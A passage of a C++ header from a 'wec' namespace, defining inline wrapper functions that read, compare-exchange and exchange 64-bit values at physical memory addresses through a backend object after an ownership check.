        return backend && detail::bitmap_owner_slot() == this &&
            backend->read_physical_u64(physical, value);
    }

    inline bool WEC::bitmap_compare_exchange_physical_u64(
        uint64_t physical, uint64_t expected, uint64_t desired,
        uint64_t* observed) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this &&
            backend->compare_exchange_physical_u64(
                physical, expected, desired, observed);
    }

    inline bool WEC::bitmap_exchange_physical_u64(
        uint64_t physical, uint64_t desired, uint64_t* observed) noexcept {
        auto* backend = detail::bitmap_backend_slot();
        return backend && detail::bitmap_owner_slot() == this &&
            backend->exchange_physical_u64(physical, desired, observed);
    }

} // namespace wec
